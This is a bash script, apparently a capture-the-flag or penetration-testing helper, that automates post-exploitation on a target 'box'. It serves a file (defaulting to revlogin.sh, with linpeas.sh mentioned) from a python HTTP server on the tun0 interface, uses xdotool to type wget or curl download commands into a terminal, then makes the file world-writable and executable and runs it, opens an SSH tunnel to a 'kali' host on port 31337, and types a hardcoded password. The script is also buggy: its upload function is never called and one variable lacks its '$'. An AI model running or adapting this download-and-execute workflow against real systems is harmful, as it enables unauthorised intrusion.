#!/bin/bash

# echo ""
# echo ""
# echo -e "\033[1;32m-------- created by Nketiah - Godfred ----------- \033[0m"
# sleep 1.5

#guake

read -p "enter the box ip: " tunnelip 
wait

read -p "Enter the tunnel port:" tunnelport
wait 


sleep 0.8

# start upload
working_directory="$(cd "$(dirname "$0")/.." && pwd)"

get_local_ip() {
    echo "$(ip addr show tun0 | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1)"
}

generate_random_port() {
    echo $((RANDOM + 1000))
}

check_file_exists() {
    local FILENAME=$1
    if [ ! -f "$FILENAME" ]; then
        echo "File '$FILENAME' does not exist. Please check the filename and try again."
        exit 1
    fi
}

start_http_server() {
    local IP=$(get_local_ip)
    local PORT=$(generate_random_port)

    read -p "Enter the filename to upload (press Enter for default = linpeas.sh): " FILENAME
    FILENAME=${FILENAME:-"$working_directory/miscs/revlogin.sh"}
    check_file_exists "$FILENAME"

    echo "Choose the file transfer method:"
    echo "1) wget"
    echo "2) curl"
    read -p "Enter your choice (1 or 2): " CHOICE

    case $CHOICE in
        1) METHOD="wget";;
        2) METHOD="curl";;
        *) echo "Invalid choice. Defaulting to wget."; METHOD="wget";;
    esac

    guake --hide
    echo "Serving files from: $working_directory/miscs"
    
    # Start the HTTP server in a new Terminator window
    terminator -e "cd $working_directory/miscs && python3 -m http.server $PORT --bind $IP" &
    sleep 3  # Give the server time to start

    # Prepare the command based on user choice
    if [ "$METHOD" == "wget" ]; then
        CMD="wget http://$IP:$PORT/${FILENAME##*/}"
    else
        CMD="curl -O http://$IP:$PORT/${FILENAME##*/}"
    fi

    # Find the last active Terminator window
    LAST_TERMINATOR_WINDOW=$(xdotool search --class "terminator" | tail -n 2)

    # Activate the last active window and execute the command
    xdotool windowactivate "$LAST_TERMINATOR_WINDOW"
    sleep 2 # Small delay to ensure the window is active
    xdotool type "$CMD"
    xdotool key Return

    wait_for_upload "$FILENAME"

    # Stop the HTTP server
    pkill -f "python3 -m http.server"
}

wait_for_upload() {
    local FILENAME=$1
    while [ ! -f "$FILENAME" ]; do
        sleep 1
    done
}



# end upload



#start tunnel
sleep 0.8
xdotool type "chmod 777 revlogin.sh"
xdotool key Return

sleep 0.8
xdotool type "./revlogin.sh"
xdotool key Return

sleep 0.3


# move to terminator - attacker

ssh -L $tunnelport:127.0.0.1:$tunnelport kali@tunnelip -p 31337

sleep 0.3

guake --show 


xdotool type "letmeinbrudipls"
xdotool key Return



